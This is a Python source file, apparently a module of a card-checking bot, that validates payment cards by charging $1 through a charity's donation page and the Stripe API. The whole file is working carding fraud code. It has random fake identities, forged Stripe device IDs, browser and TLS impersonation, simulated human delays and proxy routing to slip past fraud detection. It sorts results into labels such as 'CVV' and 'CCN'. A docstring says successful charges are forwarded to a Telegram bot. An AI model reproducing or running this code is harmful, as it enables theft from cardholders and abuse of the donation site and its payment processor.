"""
Stripe Charge New 1$ Gateway using rabbimizrachi.org
Charges $1 via rabbimizrachi.org donation page (via api.bhtorah.org)
All card brands supported - Successful charges forwarded to @fathiazzambot
Uses Smart-Glocal full card lookup
Enhanced with advanced stealth features: TLS fingerprinting, realistic delays, modern headers
"""

import re
import json
import random
import asyncio
import time
from typing import Dict, Any
from curl_cffi import requests
from .base import BaseGateway
from .utils import validate_card_format, generate_random_email, generate_random_name
import sys
import os
sys.path.insert(0, os.path.dirname(os.path.dirname(__file__)))
from utils.stealth import (
    get_random_user_agent,
    get_full_realistic_headers,
    get_curl_cffi_impersonate,
    random_delay_sync,
    get_realistic_time_on_page,
    StealthSession
)

# HTTP Proxy configuration from Replit Secrets (single URL)
HTTP_PROXY_URL = os.getenv('HTTP_PROXY_URL', '')

PROXY_CONFIG = {
    'http': HTTP_PROXY_URL,
    'https': HTTP_PROXY_URL
}

def get_random_proxy():
    """Return the configured proxy"""
    return PROXY_CONFIG

def generate_stripe_id(length=36):
    """Generate Stripe-style random ID"""
    chars = 'abcdefghijklmnopqrstuvwxyz0123456789'
    return ''.join(random.choice(chars) for _ in range(length))

def get_smart_glocal_card_info(card_number: str, session: StealthSession = None) -> Dict[str, Any]:
    """
    Get full card information from Smart-Glocal API
    Uses full card number instead of BIN
    Enhanced with TLS fingerprinting and realistic headers
    """
    try:
        # Smart-Glocal API endpoint with full card number
        url = f"https://payment.smart-glocal.com/api/apm/card/{card_number}/eyJib3RJZCI6NTMxNDY1MzQ4MSwiYm90QWNjb3VudCI6IjhmMDgyY2NhZDFjNGY2OWRiYzY3OGZhNDA5OTI0ZmI2Y2RlNWNjMTAiLCJjdXN0b21lcklkIjo2NDA2MTc0OTE0LCJjdXN0b21lckxvY2FsZSI6ImVuIiwicHVibGljVG9rZW4iOiJkNTVjNDk4OGVlNjg4MjQzYTY5NzcyNzc1NTVmNGI5ZTJkZTc3Y2MwY2Q1ZWZjMWYxNDUyYWVhMjljYWI0Y2IzIn0=/c1eb3d464b054cf03f532d45206a2891dfaa4ec86b3c8ee03ce5497328d4bcce"
        
        # Use session headers if provided, otherwise fallback to random
        if session:
            headers = session.get_headers()
            headers['Accept'] = 'application/json'
            impersonate = session.impersonate
        else:
            headers = get_full_realistic_headers()
            headers['Accept'] = 'application/json'
            impersonate = get_curl_cffi_impersonate()
        
        # Random delay before API call (simulate human behavior)
        random_delay_sync(0.3, 1.2)
        
        # Use curl_cffi with browser impersonation for perfect TLS fingerprint
        response = requests.get(
            url, 
            headers=headers, 
            timeout=15,
            impersonate=impersonate
        )
        
        # Update cookies if session provided
        if session:
            session.update_cookies(response.cookies)
        
        if response.status_code == 200:
            data = response.json()
            
            # Debug: Print full response
            print(f"📋 Smart-Glocal Response: {json.dumps(data, indent=2)[:800]}")
            
            # Extract cardInfo object (Smart-Glocal structure)
            card_data = data.get('cardInfo', {})
            
            if not card_data:
                print("⚠️ No cardInfo found in response")
                return None
            
            # Extract country info
            country_code_2 = card_data.get('countryCode', 'XX').upper()
            country_name = card_data.get('country', 'Unknown').title()
            
            # Extract brand
            brand = card_data.get('cardBrand', card_data.get('brand', 'Unknown')).upper()
            
            # Extract type
            card_type = card_data.get('cardType', card_data.get('type', 'Unknown')).upper()
            
            # Extract category
            category = card_data.get('cardCategory', card_data.get('category', 'Unknown')).upper()
            
            # Extract bank
            bank_name = card_data.get('bankName', card_data.get('bank', 'Unknown')).title()
            
            card_info = {
                'country': country_name,
                'country_code': country_code_2,
                'brand': brand,
                'type': card_type,
                'category': category,
                'bank': bank_name
            }
            
            print(f"✅ Smart-Glocal Full Card Lookup successful!")
            print(f"Country: {card_info['country']} ({card_info['country_code']})")
            print(f"Brand: {card_info['brand']}")
            print(f"Type: {card_info['type']}")
            print(f"Category: {card_info['category']}")
            print(f"Bank: {card_info['bank']}")
            
            return card_info
        else:
            print(f"⚠️ Smart-Glocal API returned {response.status_code}")
            return None
    except Exception as e:
        print(f"⚠️ Smart-Glocal API error: {e}")
        return None


class StripeChargeNew1Gateway(BaseGateway):
    """
    Stripe Charge New 1$ Gateway using rabbimizrachi.org
    Uses Mobile Proxy, Visa cards only
    """
    
    @property
    def name(self) -> str:
        return "Stripe Charge New 1$"
    
    @property
    def code(self) -> str:
        return "stripe_charge_new_1"
    
    @property
    def description(self) -> str:
        return "Stripe 1$ charge via rabbimizrachi.org (Mobile Proxy, All Cards)"
    
    def __init__(self):
        self.account_id = 'iQZpzWEB9u1rkkADWyi4'
        self.source = 'rabbimizrachi.org'
    
    async def check_card(
        self,
        card_number: str,
        exp_month: str,
        exp_year: str,
        cvv: str,
        user_id: int,
        turbo_mode: bool = False,
        retry_count: int = 0,
        max_retries: int = 3
    ) -> Dict[str, Any]:
        """
        Check card using Stripe Charge New 1$ (rabbimizrachi.org) flow
        """
        print("\n" + "=" * 60)
        print("🚀 STRIPE CHARGE NEW 1$ GATEWAY (RABBIMIZRACHI.ORG)")
        print("=" * 60)
        
        if not validate_card_format(card_number, exp_month, exp_year, cvv):
            return {
                'status': 'Error',
                'message': 'Invalid card format',
                'response': 'Invalid card format',
                'gateway': self.code
            }
        
        try:
            # Initialize stealth session first for consistent fingerprinting
            session = StealthSession()
            
            # Get card info from Smart-Glocal using full card number with session
            print("\n🔍 Looking up card info (Smart-Glocal Full Card)...")
            print("=" * 60)
            
            card_info = get_smart_glocal_card_info(card_number, session)
            
            if not card_info:
                # Fallback to basic info if Smart-Glocal fails
                print("⚠️ Using basic card info")
                card_info = {
                    'country': 'Unknown',
                    'country_code': 'XX',
                    'brand': 'VISA',
                    'type': 'Unknown',
                    'category': 'Unknown',
                    'bank': 'Unknown'
                }
            
            print(f"🌍 Card Country: {card_info.get('country', 'Unknown')}")
            print(f"💳 Card Brand: {card_info.get('brand', 'Unknown')}")
            print("=" * 60)
            
            # Session already initialized above for Smart-Glocal lookup
            # This ensures consistent User-Agent and TLS fingerprint across all requests
            
            first_name, last_name = generate_random_name()
            email = generate_random_email()
            
            guid = generate_stripe_id(32)
            muid = generate_stripe_id(32)
            sid = generate_stripe_id(32)
            
            # Realistic delay: User reading page before starting checkout
            random_delay_sync(0.8, 2.5)
            
            # Step 1: Create Payment Intent
            print("\n[Step 1] Creating Payment Intent...")
            print("=" * 60)
            
            # Get realistic headers from session
            headers_step1 = session.get_headers(
                referer='https://rabbimizrachi.org/',
                origin='https://rabbimizrachi.org'
            )
            headers_step1.update({
                'Accept': 'application/json, text/plain, */*',
                'account-id': self.account_id,
                'Content-Type': 'application/json',
                'device-id': '1',
            })
            
            payment_intent_data = {
                'source': self.source,
                'account_id': self.account_id,
                'amount': '1',
                'name': f'{first_name} {last_name}',
                'email': email
            }
            
            print(f"Name: {first_name} {last_name}")
            print(f"Email: {email}")
            print(f"Amount: $1")
            
            # Realistic delay: Filling form fields (typing name, email)
            random_delay_sync(1.0, 3.0)
            
            # Use curl_cffi with TLS fingerprinting matching session User-Agent
            response_step1 = requests.post(
                'https://api.bhtorah.org/payments/payment-intents',
                headers=headers_step1,
                json=payment_intent_data,
                proxies=get_random_proxy(),
                timeout=30,
                impersonate=session.impersonate
            )
            
            # Update cookies from response
            session.update_cookies(response_step1.cookies)
            
            print(f"Status Code: {response_step1.status_code}")
            
            if response_step1.status_code not in [200, 201]:
                print(f"❌ Failed to create payment intent: {response_step1.status_code}")
                return await self._retry_check(
                    card_number, exp_month, exp_year, cvv, user_id,
                    turbo_mode, retry_count, max_retries, "HTTP error"
                )
            
            try:
                intent_response = response_step1.json()
            except:
                print("❌ Failed to parse JSON response")
                return await self._retry_check(
                    card_number, exp_month, exp_year, cvv, user_id,
                    turbo_mode, retry_count, max_retries, "JSON parse error"
                )
            
            payment_intent_id = intent_response.get('id')
            client_secret = intent_response.get('client_secret')
            
            if not payment_intent_id or not client_secret:
                print(f"❌ Missing payment intent ID or client secret")
                print(f"Response: {intent_response}")
                return await self._retry_check(
                    card_number, exp_month, exp_year, cvv, user_id,
                    turbo_mode, retry_count, max_retries, "Missing intent data"
                )
            
            print(f"✅ Payment Intent ID: {payment_intent_id}")
            print(f"✅ Client Secret: {client_secret[:30]}...")
            
            # Step 2: Confirm Payment Intent
            print("\n[Step 2] Confirming Payment Intent with Card...")
            print("=" * 60)
            print(f"Card: ****{card_number[-4:]}")
            print(f"Expiry: {exp_month}/{exp_year}")
            
            # Realistic delay: User entering card details
            random_delay_sync(2.0, 4.5)
            
            # Get realistic headers with session persistence
            headers_step2 = session.get_headers(
                referer='https://js.stripe.com/',
                origin='https://js.stripe.com'
            )
            headers_step2.update({
                'Accept': 'application/json',
                'Content-Type': 'application/x-www-form-urlencoded',
            })
            
            # Use realistic time on page based on actual session duration
            time_on_page = session.get_session_duration()
            
            confirm_data = {
                'payment_method_data[type]': 'card',
                'payment_method_data[billing_details][name]': f'{first_name} {last_name}',
                'payment_method_data[card][number]': card_number,
                'payment_method_data[card][cvc]': cvv,
                'payment_method_data[card][exp_month]': exp_month,
                'payment_method_data[card][exp_year]': exp_year,
                'payment_method_data[guid]': guid,
                'payment_method_data[muid]': muid,
                'payment_method_data[sid]': sid,
                'payment_method_data[payment_user_agent]': 'stripe.js/41ba105bc6; stripe-js-v3/41ba105bc6; split-card-element',
                'payment_method_data[referrer]': 'https://rabbimizrachi.org',
                'payment_method_data[time_on_page]': str(time_on_page),
                'expected_payment_method_type': 'card',
                'use_stripe_sdk': 'true',
                'key': 'pk_live_51H5b7aGg8QpbfTxSm91eEKFQ3VIfdEBGs07keoMbk3JktDztT6aKRADYbLaP2CTdi6vAZlVCrtuvmTyy1iB5gZVK00xPmk1GI2',
                'client_secret': client_secret,
            }
            
            # Realistic delay: Final review before submitting payment
            random_delay_sync(0.5, 1.5)
            
            # Use curl_cffi with same browser impersonation for TLS consistency
            response_step2 = requests.post(
                f'https://api.stripe.com/v1/payment_intents/{payment_intent_id}/confirm',
                headers=headers_step2,
                data=confirm_data,
                proxies=get_random_proxy(),
                timeout=30,
                impersonate=session.impersonate,
                cookies=session.cookies
            )
            
            # Update cookies
            session.update_cookies(response_step2.cookies)
            
            print(f"Status Code: {response_step2.status_code}")
            
            if response_step2.status_code not in [200, 402]:
                print(f"❌ Failed to confirm payment: {response_step2.status_code}")
                return await self._retry_check(
                    card_number, exp_month, exp_year, cvv, user_id,
                    turbo_mode, retry_count, max_retries, "HTTP error"
                )
            
            try:
                confirm_response = response_step2.json()
            except:
                print("❌ Failed to parse confirm response")
                return await self._retry_check(
                    card_number, exp_month, exp_year, cvv, user_id,
                    turbo_mode, retry_count, max_retries, "JSON parse error"
                )
            
            print(f"Response: {json.dumps(confirm_response, indent=2)[:500]}...")
            
            # Parse response
            response_text = json.dumps(confirm_response)
            message = confirm_response.get('error', {}).get('message', '') or confirm_response.get('message', '') or ''
            
            # Success check
            if 'succeeded' in response_text.lower():
                print("✅ Payment succeeded!")
                return {
                    'status': 'Success',
                    'message': 'Payment succeeded ✅',
                    'response': 'Charged $1 Successfully!',
                    'gateway': self.code,
                    'bin_info': card_info
                }
            
            # CVV / Insufficient funds
            if 'insufficient funds' in message.lower():
                print("✅ CVV - Insufficient funds")
                return {
                    'status': 'CVV',
                    'message': 'CVV ✅',
                    'response': 'Insufficient Funds ✅',
                    'gateway': self.code,
                    'bin_info': card_info
                }
            
            # CCN - Security code incorrect
            if 'security code is incorrect' in message.lower() or 'security code is invalid' in message.lower():
                print("✅ CCN - Security code incorrect")
                return {
                    'status': 'CCN',
                    'message': 'CCN ✅',
                    'response': 'Security Code Incorrect ✅',
                    'gateway': self.code,
                    'bin_info': card_info
                }
            
            # Requires Action (3DS)
            if 'requires_action' in response_text.lower():
                print("⚠️ Requires Action (3DS)")
                return {
                    'status': 'Requires Action',
                    'message': '3DS Required',
                    'response': 'Authentication Required',
                    'gateway': self.code,
                    'bin_info': card_info
                }
            
            # All other cases - Declined
            print(f"❌ Card declined: {message}")
            return {
                'status': 'Declined',
                'message': 'Declined ❌',
                'response': message or 'Card declined by issuer',
                'gateway': self.code,
                'bin_info': card_info
            }
            
        except requests.exceptions.Timeout:
            print("⚠️ Request timeout, retrying...")
            return await self._retry_check(
                card_number, exp_month, exp_year, cvv, user_id,
                turbo_mode, retry_count, max_retries, "Timeout"
            )
        except requests.exceptions.ProxyError:
            print("⚠️ Proxy error, retrying...")
            return await self._retry_check(
                card_number, exp_month, exp_year, cvv, user_id,
                turbo_mode, retry_count, max_retries, "Proxy error"
            )
        except Exception as e:
            print(f"❌ Unexpected error: {str(e)}")
            import traceback
            print(traceback.format_exc())
            return await self._retry_check(
                card_number, exp_month, exp_year, cvv, user_id,
                turbo_mode, retry_count, max_retries, str(e)
            )
    
    async def _retry_check(
        self,
        card_number: str,
        exp_month: str,
        exp_year: str,
        cvv: str,
        user_id: int,
        turbo_mode: bool,
        retry_count: int,
        max_retries: int,
        reason: str
    ) -> Dict[str, Any]:
        """Retry logic with exponential backoff"""
        if retry_count < max_retries:
            retry_count += 1
            wait_time = min(2 ** retry_count, 10)
            print(f"⚠️ Retry {retry_count}/{max_retries} after {wait_time}s (Reason: {reason})")
            await asyncio.sleep(wait_time)
            return await self.check_card(
                card_number, exp_month, exp_year, cvv, user_id,
                turbo_mode, retry_count, max_retries
            )
        else:
            print(f"❌ Max retries reached. Reason: {reason}")
            return {
                'status': 'Error',
                'message': f'Failed after {max_retries} retries',
                'response': f'Error: {reason}',
                'gateway': self.code
            }
